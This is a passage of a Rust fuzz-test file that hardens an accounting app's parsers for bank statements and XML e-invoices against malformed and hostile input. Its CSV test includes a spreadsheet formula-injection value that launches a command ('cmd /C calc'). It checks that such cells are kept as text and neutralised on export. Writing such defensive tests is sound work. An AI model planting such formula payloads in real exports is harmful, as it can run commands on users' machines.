//! Robustness tests for every parser of untrusted input (docs/SECURITY-MODEL.md, "Security tests"): seeded,
//! structure-aware mutations of valid samples (bit flips, truncation, duplication, huge fields, deep nesting,
//! invalid UTF-8, BOMs, mixed line endings) and corpora of hostile cases. A parser may refuse anything, but it
//! never panics, never hangs and never answers with more than its input warrants.
//!
//! Every test is named `fuzz_*`. `SECURITY_ITERATIONS=<n>` raises each target's iteration count to `n` (never
//! below its default); a failure prints the target, the iteration and the input, and reproduces from the fixed seed.

use std::panic::{AssertUnwindSafe, catch_unwind};
use std::sync::mpsc;
use std::time::{Duration, Instant};

use rust_decimal::Decimal;
use serde_json::{Value, json};

/// xorshift64*: tiny and deterministic, so every failure reproduces.
pub(crate) struct Rng(u64);

impl Rng {
    pub(crate) fn new(seed: u64) -> Self {
        Self(seed | 1)
    }
    pub(crate) fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.0 = x;
        x.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }
    pub(crate) fn below(&mut self, n: usize) -> usize {
        if n == 0 { 0 } else { (self.next() % n as u64) as usize }
    }
    pub(crate) fn pick<'a, T>(&mut self, xs: &'a [T]) -> &'a T {
        &xs[self.below(xs.len())]
    }
    /// A short random string of characters parsers care about, multi-byte ones included.
    pub(crate) fn text(&mut self, max: usize) -> String {
        const CHARS: &[char] = &[
            'a', 'Z', '0', '9', ' ', '-', '.', ',', ';', ':', '/', '\\', '<', '>', '&', '"', '\'', '=', '+', '@', '(',
            ')', '{', '}', '[', ']', '#', '%', '\t', '\n', '\r', '\0', '\u{7f}', '\u{a0}', 'é', 'ش', '€', '\u{feff}',
            '\u{fffe}', '\u{ffff}', '😀', '\u{202e}',
        ];
        (0..self.below(max + 1)).map(|_| *self.pick(CHARS)).collect()
    }
}

pub(crate) fn iterations(default: usize) -> usize {
    std::env::var("SECURITY_ITERATIONS").ok().and_then(|v| v.parse::<usize>().ok()).map_or(default, |n| n.max(default))
}

const INTERESTING: &[u8] = b"\x00\x7f\xff\x80\xc0<>&\"',;\t|\n\r:/\\#%(){}[]-.09=+@^?";
const BOMS: &[&[u8]] = &[b"\xEF\xBB\xBF", b"\xFF\xFE", b"\xFE\xFF", b"\x00\x00\xFE\xFF", b"\xEF\xBB\xBF\xEF\xBB\xBF"];
const BAD_UTF8: &[&[u8]] = &[b"\xC3", b"\xFF\xFE", b"\xED\xA0\x80", b"\xF4\x90\x80\x80", b"\x80", b"\xE2\x82"];
const NESTING: &[(&str, &str)] = &[("<a>", "</a>"), ("(", ")"), ("[", "]"), ("{\"a\":", "}"), ("<<", ">>"), ("((", "")];
/// Largest mutated input: enough for every size check, small enough for thousands of runs.
const MAX_INPUT: usize = 2 * 1024 * 1024;

/// One to four structure-aware mutations of `seed`; `dict` holds the format's own tokens.
pub(crate) fn mutate(rng: &mut Rng, seed: &[u8], dict: &[&[u8]]) -> Vec<u8> {
    let mut b = seed.to_vec();
    for _ in 0..1 + rng.below(4) {
        let at = rng.below(b.len() + 1);
        let end = (at + 1 + rng.below(64)).min(b.len());
        let token: Vec<u8> =
            if dict.is_empty() || rng.below(3) == 0 { vec![*rng.pick(INTERESTING)] } else { rng.pick(dict).to_vec() };
        match rng.below(14) {
            0 if !b.is_empty() => {
                let i = rng.below(b.len());
                b[i] ^= 1 << rng.below(8);
            }
            1 if !b.is_empty() => {
                let i = rng.below(b.len());
                b[i] = *rng.pick(INTERESTING);
            }
            2 => b.truncate(at),
            3 if at < end => {
                let chunk = b[at..end].repeat(1 + rng.below(8));
                let to = rng.below(b.len() + 1);
                b.splice(to..to, chunk);
            }
            4 if at < end => {
                b.drain(at..end);
            }
            5 => {
                // A huge field: one token repeated up to ~100 KB.
                let n = (1000 + rng.below(100_000)) / token.len().max(1);
                b.splice(at..at, token.repeat(n));
            }
            6 => {
                let (open, close) = *rng.pick(NESTING);
                let n = 50 + rng.below(3000);
                let mut deep = open.repeat(n);
                if rng.below(2) == 0 {
                    deep += &close.repeat(n);
                }
                b.splice(at..at, deep.into_bytes());
            }
            7 => {
                b.splice(at..at, rng.pick(BAD_UTF8).to_vec());
            }
            8 => {
                b.splice(0..0, rng.pick(BOMS).to_vec());
            }
            9 => {
                let to: &[u8] = rng.pick(&[b"\r\n".as_slice(), b"\r", b"\n\r", b"\n\n"]);
                let mut out = Vec::with_capacity(b.len());
                for &c in &b {
                    if c == b'\n' && rng.below(2) == 0 {
                        out.extend_from_slice(to);
                    } else {
                        out.push(c);
                    }
                }
                b = out;
            }
            10 | 11 => {
                b.splice(at..at, token);
            }
            12 => {
                let n = 1 + rng.below(32);
                let noise: Vec<u8> = (0..n).map(|_| rng.next() as u8).collect();
                b.splice(at..at, noise);
            }
            _ if at < end => {
                b.splice(at..end, token);
            }
            _ => {}
        }
    }
    b.truncate(MAX_INPUT);
    b
}

fn show(input: &[u8]) -> String {
    let s = String::from_utf8_lossy(&input[..input.len().min(400)]).escape_debug().to_string();
    format!("{} bytes: \"{s}\"{}", input.len(), if input.len() > 400 { "…" } else { "" })
}

/// Runs `target` on every `corpus` case, then on `default_iters` mutations of the `seeds`, on a worker
/// thread: a panic or an input that takes longer than `limit` fails the test with that input.
pub(crate) fn fuzz_with(
    name: &str,
    seeds: Vec<Vec<u8>>,
    dict: &'static [&'static [u8]],
    corpus: Vec<Vec<u8>>,
    default_iters: usize,
    limit: Duration,
    target: impl Fn(&[u8]) + Send + 'static,
) {
    let iters = iterations(default_iters);
    let seed = name.bytes().fold(0xcbf2_9ce4_8422_2325u64, |h, b| (h ^ u64::from(b)).wrapping_mul(0x100_0000_01b3));
    let total = corpus.len() + iters;
    let (tx, rx) = mpsc::channel::<Result<(), Vec<u8>>>();
    let current = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
    let shared = current.clone();
    let started = Instant::now();
    let worker = std::thread::spawn(move || {
        let mut rng = Rng::new(seed);
        for i in 0..total {
            let input = match corpus.get(i) {
                Some(c) => c.clone(),
                None if seeds.is_empty() => (0..rng.below(4096)).map(|_| rng.next() as u8).collect(),
                None => {
                    let s = rng.below(seeds.len());
                    mutate(&mut rng, &seeds[s], dict)
                }
            };
            if let Ok(mut c) = shared.lock() {
                c.clone_from(&input);
            }
            let r = catch_unwind(AssertUnwindSafe(|| target(&input))).map_err(|_| input);
            let failed = r.is_err();
            if tx.send(r).is_err() || failed {
                return;
            }
        }
    });
    for i in 0..total {
        match rx.recv_timeout(limit) {
            Ok(Ok(())) => {}
            Ok(Err(input)) => panic!("{name}: panic on input #{i} (corpus first, then mutations): {}", show(&input)),
            Err(mpsc::RecvTimeoutError::Timeout) => {
                let input = current.lock().map(|c| c.clone()).unwrap_or_default();
                panic!("{name}: input #{i} ran longer than {limit:?}: {}", show(&input));
            }
            Err(mpsc::RecvTimeoutError::Disconnected) => panic!("{name}: worker stopped at input #{i}"),
        }
    }
    worker.join().expect("worker");
    eprintln!("{name}: {total} inputs ({iters} mutations) in {:.2?}", started.elapsed());
}

pub(crate) fn fuzz(
    name: &str,
    seeds: Vec<Vec<u8>>,
    dict: &'static [&'static [u8]],
    corpus: Vec<Vec<u8>>,
    default_iters: usize,
    target: impl Fn(&[u8]) + Send + 'static,
) {
    fuzz_with(name, seeds, dict, corpus, default_iters, Duration::from_secs(10), target);
}

fn lossy(b: &[u8]) -> String {
    String::from_utf8_lossy(b).into_owned()
}

fn seeds(texts: &[&str]) -> Vec<Vec<u8>> {
    texts.iter().map(|t| t.as_bytes().to_vec()).collect()
}

/// Inputs every text parser must survive.
pub(crate) fn nasty_texts() -> Vec<Vec<u8>> {
    let mut out: Vec<Vec<u8>> = vec![
        Vec::new(),
        b"\xEF\xBB\xBF".to_vec(),
        b"\xFF\xFE\x00<\x00a\x00>".to_vec(),
        b"\0\0\0\0".to_vec(),
        b"\r\r\r\n\n\r".to_vec(),
        "\"".repeat(10_001).into_bytes(),
        ",".repeat(200_000).into_bytes(),
        ";\t|".repeat(50_000).into_bytes(),
        "a".repeat(1 << 20).into_bytes(),
        "\n".repeat(300_000).into_bytes(),
        "<".repeat(100_000).into_bytes(),
        "<a>".repeat(100_000).into_bytes(),
        "&#".repeat(100_000).into_bytes(),
        "(".repeat(100_000).into_bytes(),
        "9".repeat(100_000).into_bytes(),
        "-".repeat(100_000).into_bytes(),
        "79228162514264337593543950335".into(),
        "-79228162514264337593543950335".into(),
        "0.0000000000000000000000000001".into(),
        "1e400".into(),
        "NaN".into(),
        "\u{202e}\u{fffe}\u{ffff}😀".into(),
    ];
    out.push(b"\xC3\x28\xA0\xA1\xE2\x28\xA1\xF0\x28\x8C\xBC".to_vec());
    out
}

// ---------------------------------------------------------------------------
// Bank statements: CSV, MT940, CAMT.053, OFX, QIF
// ---------------------------------------------------------------------------

mod bank {
    use super::*;
    use crate::bank::statement::{self, CsvMapping};

    pub(super) const CSV: &str = "Gulf Trust Bank Account Statement\nAccount;AE070331234567890123456\n\n\
        Transaction Date;Description;Ref No.;Debit;Credit;Running Balance\n\
        01/12/2026;\"Salary; December\";R1;;10,000.00;10,000.00\n\
        02/12/2026;\"DEWA \"\"Bill\"\"\";R2;1,050.00;;8,950.00\n;Closing balance;;;;8,950.00\n";
    const CSV2: &str = "Date,Details,Amount\n12/31/2026,Card fee,-25.00\n12/30/2026,Refund,10\n05-Dec-2026,X,(1.5)\n";
    pub(super) const MT940: &str = ":20:STARTUMSE\n:25:AE070331234567890123456\n:28C:00001/001\n:60F:C261130AED1000,00\n\
        :61:2612011201C1050,00NTRFINV-00001//BANKREF1\n:86:PAYMENT FROM OASIS RETAIL\nINV-00001\n\
        :61:261202D25,50NMSCNONREF\n:86:?20MONTHLY FEE?21ACCOUNT\n:62F:C261202AED2024,50\n-";
    pub(super) const CAMT: &str = r#"<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt>
        <Acct><Id><IBAN>AE070331234567890123456</IBAN></Id><Ccy>AED</Ccy></Acct>
        <Bal><Tp><CdOrPrtry><Cd>OPBD</Cd></CdOrPrtry></Tp><Amt Ccy="AED">100.00</Amt><CdtDbtInd>CRDT</CdtDbtInd></Bal>
        <Ntry><Amt Ccy="AED">1050.00</Amt><CdtDbtInd>CRDT</CdtDbtInd><BookgDt><Dt>2026-12-01</Dt></BookgDt><AcctSvcrRef>B1</AcctSvcrRef>
          <NtryDtls><TxDtls><Refs><EndToEndId>E2E-1</EndToEndId></Refs><RltdPties><Dbtr><Nm>Oasis Retail LLC</Nm></Dbtr></RltdPties>
          <RmtInf><Ustrd>INV-00001</Ustrd></RmtInf></TxDtls></NtryDtls></Ntry>
        <Ntry><Amt Ccy="AED">20.00</Amt><CdtDbtInd>DBIT</CdtDbtInd><BookgDt><DtTm>2026-12-02T10:00:00</DtTm></BookgDt>
          <AddtlNtryInf>Service charge</AddtlNtryInf><AcctSvcrRef>B2</AcctSvcrRef></Ntry>
    </Stmt></BkToCstmrStmt></Document>"#;
    const OFX_SGML: &str = "OFXHEADER:100\r\nDATA:OFXSGML\r\nVERSION:102\r\n\r\n<OFX><CREDITCARDMSGSRSV1><CCSTMTTRNRS><CCSTMTRS>\r\n\
        <CURDEF>AED<CCACCTFROM><ACCTID>4111XXXXXXXX1111</CCACCTFROM><BANKTRANLIST>\r\n\
        <STMTTRN><TRNTYPE>DEBIT<DTPOSTED>20261203120000[+4:GST]<TRNAMT>-105.00<FITID>C1<NAME>ADNOC &amp; CO<MEMO>FUEL\r\n\
        </STMTTRN><STMTTRN><TRNTYPE>CREDIT<DTPOSTED>20261210<TRNAMT>2,500.00<FITID>C2<NAME>PAYMENT THANK YOU</STMTTRN>\r\n\
        </BANKTRANLIST></CCSTMTRS></CCSTMTTRNRS></CREDITCARDMSGSRSV1></OFX>";
    const OFX_XML: &str = "<?xml version=\"1.0\"?><?OFX OFXHEADER=\"200\" VERSION=\"220\"?><OFX><BANKMSGSRSV1><STMTTRNRS><STMTRS>\
        <CURDEF>USD</CURDEF><BANKACCTFROM><ACCTID>AE070331234567890123456</ACCTID></BANKACCTFROM><BANKTRANLIST>\
        <STMTTRN><TRNTYPE>DEBIT</TRNTYPE><DTPOSTED>20261205</DTPOSTED><TRNAMT>-40.5</TRNAMT><FITID>X9</FITID>\
        <CHECKNUM>1001</CHECKNUM><NAME>Gulf Paper</NAME></STMTTRN></BANKTRANLIST></STMTRS></STMTTRNRS></BANKMSGSRSV1></OFX>";
    const QIF: &str = "!Account\nNVisa Business\nTCCard\n^\n!Type:CCard\nD03/12/2026\nT-1,050.00\nPDEWA\nMBill 99\nN77\n^\n\
        D25/12'26\nU2500\nPPayment\n^\nDnot a date\nT1\n^\n";

    const DICT: &[&[u8]] = &[
        b",",
        b";",
        b"\t",
        b"|",
        b"\"",
        b"\"\"",
        b"\n",
        b"\r\n",
        b"01/12/2026",
        b"2026-12-01",
        b"31/02/2026",
        b"Dec",
        b"1,234.56",
        b"(1.00)",
        b"1.00-",
        b"CR",
        b"DR",
        b"79228162514264337593543950335",
        b"-79228162514264337593543950335",
        b"0.0000000000000000000000000001",
        b":61:",
        b":60F:",
        b":86:",
        b":20:",
        b"?20",
        b"C",
        b"D",
        b"RC",
        b"RD",
        b"<Ntry>",
        b"</Ntry>",
        b"<Amt>",
        b"</Amt>",
        b"<Stmt>",
        b"<Bal>",
        b"OPBD",
        b"CRDT",
        b"DBIT",
        b"<STMTTRN>",
        b"</STMTTRN>",
        b"<TRNAMT>",
        b"<DTPOSTED>",
        b"^",
        b"!Type:Bank\n",
        b"!Account\n",
        b"D",
        b"T",
        b"U",
        b"=HYPERLINK(\"x\")",
    ];

    /// The parse result is never larger than its input warrants.
    fn check(text: &str, p: &statement::Parsed) {
        assert!(p.lines.len() + p.errors.len() <= text.len() + 1, "more lines than input");
        assert!(p.sample.len() <= 12);
    }

    fn mapping(rng: &mut Rng) -> CsvMapping {
        let col = |rng: &mut Rng| match rng.below(5) {
            0 => None,
            1 => Some(usize::MAX - rng.below(3)),
            _ => Some(rng.below(8)),
        };
        CsvMapping {
            header_row: if rng.below(4) == 0 { usize::MAX - rng.below(3) } else { rng.below(6) },
            date: col(rng),
            description: (0..rng.below(4)).filter_map(|_| col(rng)).collect(),
            amount: col(rng),
            debit: col(rng),
            credit: col(rng),
            balance: col(rng),
            reference: col(rng),
            counterparty: col(rng),
            date_format: rng.pick(&["auto", "dmy", "mdy", "ymd", "", "xyz"]).to_string(),
            decimal_comma: rng.below(2) == 0,
        }
    }

    fn target(format: &'static str) -> impl Fn(&[u8]) + Send + 'static {
        move |b: &[u8]| {
            let text = lossy(b);
            let mut rng = Rng::new(b.len() as u64 ^ u64::from(b.first().copied().unwrap_or(7)));
            let detected = statement::detect(&text);
            for (f, m) in [(format, None), (detected, None), ("csv", Some(mapping(&mut rng)))] {
                if let Ok(p) = statement::parse(&text, f, m) {
                    check(&text, &p);
                }
            }
        }
    }

    #[test]
    fn fuzz_bank_csv() {
        fuzz(
            "bank csv",
            seeds(&[
                CSV,
                CSV2,
                "Date,Description,Amount\n01-OCT-2026,Rent,-100\n2026-10-01T10:00:00Z,Fee,-2\n",
                "Date,Description,Amount\n01/12/2026,Fee,−100.00 DR\n02/12/2026,Refund,-100 CR\n",
            ]),
            DICT,
            nasty_texts(),
            3000,
            target("csv"),
        );
    }

    #[test]
    fn fuzz_bank_mt940() {
        fuzz("bank mt940", seeds(&[MT940]), DICT, nasty_texts(), 3000, target("mt940"));
    }

    #[test]
    fn fuzz_bank_camt053() {
        let batch = CAMT.replace("</NtryDtls>", "<TxDtls><Refs><EndToEndId>R2</EndToEndId></Refs></TxDtls></NtryDtls>");
        let mixed = CAMT.replace("</Stmt>", "</Stmt><Stmt><Acct><Ccy>USD</Ccy></Acct></Stmt>");
        fuzz("bank camt053", seeds(&[CAMT, &batch, &mixed]), DICT, nasty_texts(), 3000, target("camt053"));
    }

    #[test]
    fn fuzz_bank_ofx() {
        fuzz("bank ofx", seeds(&[OFX_SGML, OFX_XML]), DICT, nasty_texts(), 3000, target("ofx"));
    }

    #[test]
    fn fuzz_bank_qif() {
        fuzz("bank qif", seeds(&[QIF]), DICT, nasty_texts(), 3000, target("qif"));
    }

    /// A bank bridge's answer of notifications (`bankfeeds::read_events`): never a panic, never more ids
    /// or lines than events, ids printable and short.
    #[test]
    fn fuzz_bank_notifications() {
        let answer = r#"{"events":[{"id":"e1","at":"2026-12-14T09:00:00+04:00","kind":"transaction","account":"A1",
"line":{"id":"n1","booking_date":"2026-12-14","amount":"-100.00","currency":"AED","description":"Transfer","bank_reference":"R1"}},
{"id":"e2","at":"2026-12-14T10:00:00Z","kind":"payment_status","status":"completed","reference":"P1"}],"more":true}"#;
        let now = time::OffsetDateTime::now_utc();
        fuzz("bank notifications", seeds(&[answer]), DICT, nasty_texts(), 3000, move |b| {
            let Ok(v) = serde_json::from_slice::<serde_json::Value>(b) else { return };
            let (ack, lines, newest) = crate::bankfeeds::read_events(&v, now);
            let n = v["events"].as_array().map_or(0, Vec::len);
            assert!(ack.len() <= n && lines.values().map(Vec::len).sum::<usize>() <= ack.len());
            assert!(ack.iter().all(|i| !i.is_empty() && i.len() <= 128 && i.bytes().all(|c| c.is_ascii_graphic())));
            assert!(newest.is_none_or(|t| t <= now));
        });
    }

    /// Regressions: running balances and amounts at the edge of `Decimal` are refused, not a panic.
    #[test]
    fn fuzz_bank_extreme_amounts() {
        let max = "79228162514264337593543950335";
        let mt = format!(":20:X\n:60F:C261130AED{max}\n:61:261201C{max}NTRFX\n:61:261201C{max}NTRFX\n-");
        let p = statement::parse(&mt, "mt940", None).unwrap();
        assert!(p.lines.iter().all(|l| l.amount.abs() < Decimal::from(10_000_000_000_000i64)));
        let camt = CAMT.replace("1050.00", max).replace("100.00", max);
        let p = statement::parse(&camt, "camt053", None).unwrap();
        assert!(p.lines.iter().all(|l| l.amount.abs() < Decimal::from(10_000_000_000_000i64)));
        let csv = format!("Date,Description,Debit,Credit\n01/12/2026,x,-{max},{max}\n");
        let _ = statement::parse(&csv, "csv", None).unwrap();
        // A remembered or sent mapping that points past every row.
        let m = CsvMapping { header_row: usize::MAX, date: Some(usize::MAX), ..Default::default() };
        assert!(statement::parse(CSV, "csv", Some(m)).unwrap().lines.is_empty());
    }

    /// CSV edge cases: formula prefixes kept as text (never evaluated here; exports neutralise them), mixed
    /// delimiters, unterminated quotes, 1 MB lines and every BOM.
    #[test]
    fn fuzz_csv_edge_cases() {
        let formulas = "Date,Description,Amount\n01/12/2026,\"=HYPERLINK(\"\"http://x\"\")\",5\n02/12/2026,+cmd|' /C calc'!A0,6\n\
            03/12/2026,@SUM(1+1),7\n04/12/2026,\t=1+1,8\n05/12/2026,-2+3,9\n";
        let p = statement::parse(formulas, "csv", None).unwrap();
        let d: Vec<&str> = p.lines.iter().map(|l| l.description.as_str()).collect();
        assert_eq!(d, ["=HYPERLINK(\"http://x\")", "+cmd|' /C calc'!A0", "@SUM(1+1)", "=1+1", "-2+3"]);
        for raw in ["=1+1", "+1+1", "-1+1", "@A1", "\t=1", "\r=1", "=HYPERLINK(\"x\")"] {
            let cell = crate::filings::csv_cell(&json!(raw));
            let inner = &cell[1..cell.len() - 1];
            assert!(inner.starts_with('\''), "{raw:?} exported as {cell:?}");
        }
        assert_eq!(crate::filings::csv_cell(&json!("-12.50")), "\"-12.50\"", "numbers stay numbers");
        let mixed = "Date;Description,Amount\n01/12/2026;a,5\n02/12/2026;b;6,7\n";
        let _ = statement::parse(mixed, "csv", None).unwrap();
        let open = "Date,Description,Amount\n01/12/2026,\"never closed,5\n02/12/2026,b,6\n";
        let p = statement::parse(open, "csv", None).unwrap();
        assert!(p.lines.len() <= 1, "an unterminated quote swallows the rest, it does not invent lines");
        let long = format!("Date,Description,Amount\n01/12/2026,{},5\n", "x".repeat(1 << 20));
        assert_eq!(statement::parse(&long, "csv", None).unwrap().lines[0].description.len(), 1 << 20);
        for bom in ["\u{feff}", "\u{feff}\u{feff}", "\u{fffe}"] {
            let _ = statement::parse(&format!("{bom}{CSV2}"), "csv", None).unwrap();
        }
        assert_eq!(statement::parse(&format!("\u{feff}{CSV2}"), "csv", None).unwrap().lines.len(), 3);
        let utf16: Vec<u8> = b"\xFF\xFE".iter().copied().chain(CSV2.bytes().flat_map(|c| [c, 0])).collect();
        // The app sends UTF-16 as text; read as UTF-8 it is full of NUL and refused, not turned into lines.
        assert_eq!(statement::parse(&lossy(&utf16), "csv", None).unwrap_err(), "not_a_statement");
    }
}

// ---------------------------------------------------------------------------
// Inbound UBL / PINT AE, Tally XML, XML attacks
// ---------------------------------------------------------------------------

mod xml {
    use super::*;

    pub(super) const UBL: &str = r#"<?xml version="1.0" encoding="UTF-8"?>
<Invoice xmlns="urn:oasis:names:specification:ubl:schema:xsd:Invoice-2"
  xmlns:cac="urn:oasis:names:specification:ubl:schema:xsd:CommonAggregateComponents-2"
  xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2">
  <cbc:ID>SUP-001</cbc:ID><cbc:IssueDate>2026-11-20</cbc:IssueDate><cbc:InvoiceTypeCode>380</cbc:InvoiceTypeCode>
  <cbc:DocumentCurrencyCode>USD</cbc:DocumentCurrencyCode>
  <cac:BillingReference><cac:InvoiceDocumentReference><cbc:ID>SUP-000</cbc:ID></cac:InvoiceDocumentReference></cac:BillingReference>
  <cac:AccountingSupplierParty><cac:Party><cbc:EndpointID schemeID="0235">1001112223</cbc:EndpointID>
    <cac:PostalAddress><cac:Country><cbc:IdentificationCode>AE</cbc:IdentificationCode></cac:Country></cac:PostalAddress>
    <cac:PartyTaxScheme><cbc:CompanyID>100111222333003</cbc:CompanyID><cac:TaxScheme><cbc:ID>VAT</cbc:ID></cac:TaxScheme></cac:PartyTaxScheme>
    <cac:PartyLegalEntity><cbc:RegistrationName>Cloud Hosting FZ LLC</cbc:RegistrationName></cac:PartyLegalEntity>
  </cac:Party></cac:AccountingSupplierParty>
  <cac:AccountingCustomerParty><cac:Party><cac:PartyName><cbc:Name>Falcon</cbc:Name></cac:PartyName></cac:Party></cac:AccountingCustomerParty>
  <cac:TaxExchangeRate><cbc:CalculationRate>3.6725</cbc:CalculationRate></cac:TaxExchangeRate>
  <cac:TaxTotal><cbc:TaxAmount currencyID="USD">60.00</cbc:TaxAmount>
    <cac:TaxSubtotal><cbc:TaxableAmount currencyID="USD">1200.00</cbc:TaxableAmount><cbc:TaxAmount currencyID="USD">60.00</cbc:TaxAmount>
      <cac:TaxCategory><cbc:ID>S</cbc:ID><cbc:Percent>5</cbc:Percent><cac:TaxScheme><cbc:ID>VAT</cbc:ID></cac:TaxScheme></cac:TaxCategory></cac:TaxSubtotal>
  </cac:TaxTotal>
  <cac:TaxTotal><cbc:TaxAmount currencyID="AED">220.35</cbc:TaxAmount></cac:TaxTotal>
  <cac:LegalMonetaryTotal><cbc:LineExtensionAmount currencyID="USD">1200.00</cbc:LineExtensionAmount>
    <cbc:TaxExclusiveAmount currencyID="USD">1200.00</cbc:TaxExclusiveAmount><cbc:TaxInclusiveAmount currencyID="USD">1260.00</cbc:TaxInclusiveAmount>
    <cbc:PrepaidAmount currencyID="USD">0</cbc:PrepaidAmount><cbc:PayableAmount currencyID="USD">1260.00</cbc:PayableAmount>
  </cac:LegalMonetaryTotal>
  <cac:InvoiceLine><cbc:ID>1</cbc:ID><cbc:InvoicedQuantity unitCode="MON">12</cbc:InvoicedQuantity>
    <cbc:LineExtensionAmount currencyID="USD">1200.00</cbc:LineExtensionAmount>
    <cac:Item><cbc:Name>Cloud hosting subscription</cbc:Name><cac:ClassifiedTaxCategory><cbc:ID>S</cbc:ID><cbc:Percent>5</cbc:Percent></cac:ClassifiedTaxCategory></cac:Item>
    <cac:Price><cbc:PriceAmount currencyID="USD">100.00</cbc:PriceAmount></cac:Price>
  </cac:InvoiceLine>
</Invoice>"#;

    const TALLY: &str = r#"<ENVELOPE><BODY><IMPORTDATA><REQUESTDATA>
<TALLYMESSAGE><GROUP NAME="Sundry Debtors"><PARENT>Current Assets</PARENT></GROUP></TALLYMESSAGE>
<TALLYMESSAGE><LEDGER NAME="Oasis Retail"><PARENT>Sundry Debtors</PARENT><OPENINGBALANCE>-1500.00</OPENINGBALANCE>
  <ADDRESS.LIST><ADDRESS>Dubai</ADDRESS></ADDRESS.LIST><VATTINNUMBER>100111222333003</VATTINNUMBER><EMAIL>a@b.ae</EMAIL></LEDGER></TALLYMESSAGE>
<TALLYMESSAGE><LEDGER NAME="Sales"><PARENT>Sales Accounts</PARENT></LEDGER></TALLYMESSAGE>
<TALLYMESSAGE><LEDGER NAME="Output VAT"><PARENT>Duties &amp; Taxes</PARENT></LEDGER></TALLYMESSAGE>
<TALLYMESSAGE><STOCKITEM NAME="Widget"><OPENINGRATE>12.50/Nos</OPENINGRATE></STOCKITEM></TALLYMESSAGE>
<TALLYMESSAGE><VOUCHER VCHTYPE="Sales"><DATE>20261115</DATE><VOUCHERNUMBER>S-1</VOUCHERNUMBER><PARTYLEDGERNAME>Oasis Retail</PARTYLEDGERNAME>
  <ALLLEDGERENTRIES.LIST><LEDGERNAME>Oasis Retail</LEDGERNAME><AMOUNT>-105.00</AMOUNT>
    <BILLALLOCATIONS.LIST><NAME>S-1</NAME><BILLTYPE>New Ref</BILLTYPE><AMOUNT>-105.00</AMOUNT></BILLALLOCATIONS.LIST></ALLLEDGERENTRIES.LIST>
  <ALLLEDGERENTRIES.LIST><LEDGERNAME>Sales</LEDGERNAME><AMOUNT>100.00</AMOUNT></ALLLEDGERENTRIES.LIST>
  <ALLLEDGERENTRIES.LIST><LEDGERNAME>Output VAT</LEDGERNAME><AMOUNT>5.00</AMOUNT></ALLLEDGERENTRIES.LIST>
  <ALLINVENTORYENTRIES.LIST><STOCKITEMNAME>Widget</STOCKITEMNAME><ACTUALQTY>8 Nos</ACTUALQTY><AMOUNT>100.00</AMOUNT></ALLINVENTORYENTRIES.LIST>
</VOUCHER></TALLYMESSAGE>
<TALLYMESSAGE><VOUCHER VCHTYPE="Receipt"><DATE>20261120</DATE><ALLLEDGERENTRIES.LIST><LEDGERNAME>Oasis Retail</LEDGERNAME><AMOUNT>50.00</AMOUNT>
  <BILLALLOCATIONS.LIST><NAME>S-1</NAME><BILLTYPE>Agst Ref</BILLTYPE><AMOUNT>50.00</AMOUNT></BILLALLOCATIONS.LIST></ALLLEDGERENTRIES.LIST></VOUCHER></TALLYMESSAGE>
</REQUESTDATA></IMPORTDATA></BODY></ENVELOPE>"#;

    const DICT: &[&[u8]] = &[
        b"<",
        b">",
        b"</",
        b"/>",
        b"&amp;",
        b"&#1;",
        b"&#x0;",
        b"&e;",
        b"<![CDATA[",
        b"]]>",
        b"<!--",
        b"-->",
        b"<?x?>",
        b"xmlns=\"urn:x\"",
        b"xmlns:cbc=\"urn:evil\"",
        b"cbc:",
        b"cac:",
        b"<cbc:TaxAmount currencyID=\"AED\">",
        b"79228162514264337593543950335",
        b"-79228162514264337593543950335",
        b"0.0000000000000000000000000001",
        b"<cac:InvoiceLine>",
        b"</cac:InvoiceLine>",
        b"<cac:TaxTotal>",
        b"</cac:TaxTotal>",
        b"<AMOUNT>",
        b"</AMOUNT>",
        b"<ACTUALQTY>0.0000000000000000000000000001</ACTUALQTY>",
        b"<VOUCHER VCHTYPE=\"Sales\">",
        b"</VOUCHER>",
        b"<LEDGER NAME=\"x\">",
        b"<GROUP NAME=\"x\"><PARENT>x</PARENT></GROUP>",
        b"<DATE>20261131</DATE>",
        b"<!DOCTYPE x [<!ENTITY e \"x\">]>",
        b"<cac:AllowanceCharge><cbc:ChargeIndicator>false</cbc:ChargeIndicator><cbc:Amount currencyID=\"USD\">",
        b"<cac:ClassifiedTaxCategory><cbc:ID>AE</cbc:ID><cbc:Percent>",
        b"<cbc:ID>Z</cbc:ID>",
        b"<StandardBusinessDocument>",
        b"<cac:CommodityClassification><cbc:NatureCode>DL8.48.8.2</cbc:NatureCode>",
        b"<cbc:DueDate>Net 30</cbc:DueDate><cbc:TaxPointDate>",
        b"<cbc:PayableRoundingAmount currencyID=\"AED\">-0.02</cbc:PayableRoundingAmount>",
    ];

    pub(super) fn ubl_target(b: &[u8]) {
        let text = lossy(b);
        if let Ok(p) = crate::inbound::parse_ubl(&text) {
            assert!(p.lines.len() <= text.len());
            let _ = (crate::inbound::suggest_treatment(&p), crate::inbound::suggest_category(&p));
            let _ = crate::inbound::checks(&p, &crate::inbound::Us::default());
            // As a sale a customer raised for us (self-billing): booked from it, or refused with a field error.
            let us = crate::inbound::Us { trn: Some("100123456700003".into()), ..Default::default() };
            let _ = (crate::inbound::raised_by_buyer(&p, &us), crate::inbound::checks(&p, &us));
            if let Ok(input) = crate::invoices::received_input(&p, uuid::Uuid::nil(), None, None) {
                let t = crate::calc::compute_doc(&input.lines, &input.adjustments, &[], Decimal::ONE);
                assert!(input.lines.len() <= 500 && t.breakdown.iter().all(|b| b.taxable >= Decimal::ZERO), "{t:?}");
            }
            // Line by line: never a panic, never more lines than a purchase holds.
            let e = crate::inbound::expense_from(&p, None, None, None, None);
            assert!(e.lines.len() <= crate::expenses::MAX_LINES, "{}", e.lines.len());
            let _ = (e.validate(), e.totals(), crate::inbound::reconcile(&p, &e));
            let _ = serde_json::to_string(&p).unwrap();
            assert!(e.supplier_name.chars().count() <= 200);
        }
    }

    #[test]
    fn fuzz_inbound_ubl() {
        let cn = UBL
            .replace("Invoice-2\"", "CreditNote-2\"")
            .replace("<Invoice ", "<CreditNote ")
            .replace("</Invoice>", "</CreditNote>");
        let cn = cn.replace("InvoiceLine", "CreditNoteLine").replace("InvoicedQuantity", "CreditedQuantity");
